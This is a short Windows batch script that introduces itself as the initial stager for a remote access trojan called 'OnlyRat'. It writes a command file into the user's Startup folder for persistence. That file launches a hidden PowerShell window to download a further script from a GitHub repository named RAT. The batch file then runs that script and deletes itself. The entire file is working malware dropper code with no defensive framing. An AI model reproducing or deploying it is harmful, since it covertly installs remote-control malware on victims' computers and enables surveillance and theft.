@echo off
@REM Initial stagger for OnlyRat
@REM Created by : COSMO
@REM move into startup directory
@REM Get the initial directory
set "INITIALPATH=%cd%"
cd C:/Users/%username%/AppData/Roaming/Microsoft/Windows/Start Menu/Programs/Startup
@REM write payloads to startup
(echo powershell powershell.exe -windowstyle hidden "Invoke-WebRequest -Uri https://github.com/dktemmy/RAT/blob/main/Resources/wget.cmd?raw=true")> wget.cmd
powershell ./wget.cmd
cd "%INITIALPATH%"
del initial.cmd
